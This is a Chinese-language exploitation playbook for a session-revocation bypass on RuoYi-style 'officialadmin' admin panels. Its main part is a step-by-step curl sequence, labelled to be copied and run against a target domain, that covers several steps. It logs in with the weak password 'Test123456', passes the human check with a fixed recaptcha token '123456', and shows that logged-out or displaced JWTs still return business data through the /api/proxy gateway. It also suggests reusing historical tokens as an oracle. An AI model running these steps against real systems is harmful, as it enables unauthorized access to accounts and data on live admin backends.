# 会话吊销/过期绕过：admin-api 拒绝、proxy 网关仍放行（token 一经签发数据面永久有效）

## 适用指纹
- RuoYi 系 officialadmin 后台：前端 SPA + `/api/admin-api/**`（管理面）+ `/api/proxy/**`（业务数据面）双网关。
- token 放请求头 `token`（**不是** `Authorization: Bearer`）。
- 登录接口：`POST /api/admin-api/auth/v1/user/login`，body `{"loginEmail","password","recaptchaToken"}`；`recaptchaToken` 传 `"123456"` 即可过服务端人机校验。

## 前置条件
1. 持有任一有效账号的 JWT（弱凭据 `Test123456` 登录即可获得；或已从其它入口拿到 token）。
2. 能同时打到 `/api/admin-api/**` 与 `/api/proxy/t1/**` 两个面。

## 核心机理
- `/api/admin-api/**`：联动 Redis user_key 会话状态，单会话强制（顶号）、时间过期、登出吊销均会拒绝，返回 `code:11`（login.token.expired）/ `code:12`。
- `/api/proxy/t1/**`：业务数据面只校验 JWT 签名，**不查会话状态** → 被顶号/过期/登出的 token 仍 `code:0` 返回业务数据。
- `/api/logout`：无操作端点，返回 `code:0 data:null` 但不删除服务端会话。

## 复现步骤（照抄执行，HOST 换成目标 admin 域名）
```bash
HOST=https://<admin域名>
EP=$HOST/api/admin-api/auth/v1/user/login

# 1) 登录取 token_A
curl -s -X POST $EP -H 'Content-Type: application/json' \
  -d '{"loginEmail":"<运营账号>@devadcs01.top","password":"Test123456","recaptchaToken":"123456"}'
# 判据：200 {"code":0,"msg":"操作成功","data":{"token":"<JWT>"}} → 存 token_A

# 2) 同号再登录签发 token_B（新 user_key，顶掉旧会话）
curl -s -X POST $EP -H 'Content-Type: application/json' \
  -d '{"loginEmail":"<运营账号>@devadcs01.top","password":"Test123456","recaptchaToken":"123456"}'
# 判据：200 code:0 新 token → 存 token_B

# 3) admin-api 拒绝被顶 token_A（单会话强制生效）
curl -s "$HOST/api/admin-api/system/menu/getPermissionInfo" -H "token: $token_A"
# 判据：200 {"code":11,"msg":"login.token.expired"}

# 4) proxy 网关放行被顶 token_A（吊销失效点）
curl -s "$HOST/api/proxy/t1/advertiser-relations/current" -H "token: $token_A"
# 判据：200 {"code":0,"msg":"操作成功","data":{"bound":false,"relationCount":0,"relations":[]}}

# 5) 登出 token_B
curl -s -X POST "$HOST/api/logout" -H "token: $token_B"
# 判据：200 {"code":0,"msg":"操作成功","data":null}

# 6) 登出后 token_B 依然有效（/api/logout 无操作）
curl -s "$HOST/api/admin-api/system/menu/getPermissionInfo" -H "token: $token_B"
# 判据：200 code:0 且返回全量权限数据（而非 code:11/12）

# 7) 对照组：确认 proxy 确实验签
TAMPERED=$(printf '%s' "$token_B" | sed 's/.$/x/')
curl -s "$HOST/api/proxy/t1/advertiser-relations/current" -H "token: $TAMPERED"
# 判据：200 {"code":6002,"msg":"未登录"}（签名篡改被拒，证明 proxy 只验签不验会话）
```

## 命中判据总结
- admin-api 侧 `code:11/12` 拒绝 + 同一 token proxy 侧 `code:0` 放行 = **会话吊销绕过成立**。
- `/api/logout` 返回 `code:0` 后 token 仍能取数据 = **logout 无操作成立**。
- 篡改 JWT 签名后 proxy 返回 `6002 未登录` = proxy 有验签（排除"完全不鉴权"误判）。

## 失败/证伪的常见原因
- proxy 网关若与 admin-api 共用同一 Redis user_key 会话校验，则被顶/登出 token 在 proxy 也 code:11 → 不成立。
- `/api/logout` 若真正删除会话（登出后 token 立刻 code:11/12），则不成立。
- 单会话强制若未开启（不顶号），步骤 3 会一直 code:0，需先确认后端开单会话。
- `recaptchaToken` 若服务端强校验，需先过掉人机校验（本类目标传 `"123456"` 即可）。

## 影响
- 已"登出"/被顶号/过期 token 在数据面永久有效，账号泄漏后无有效止损手段。
- 可把 admin-api 会话审计与 proxy 数据面做成双态 oracle，枚举/复用历史 token。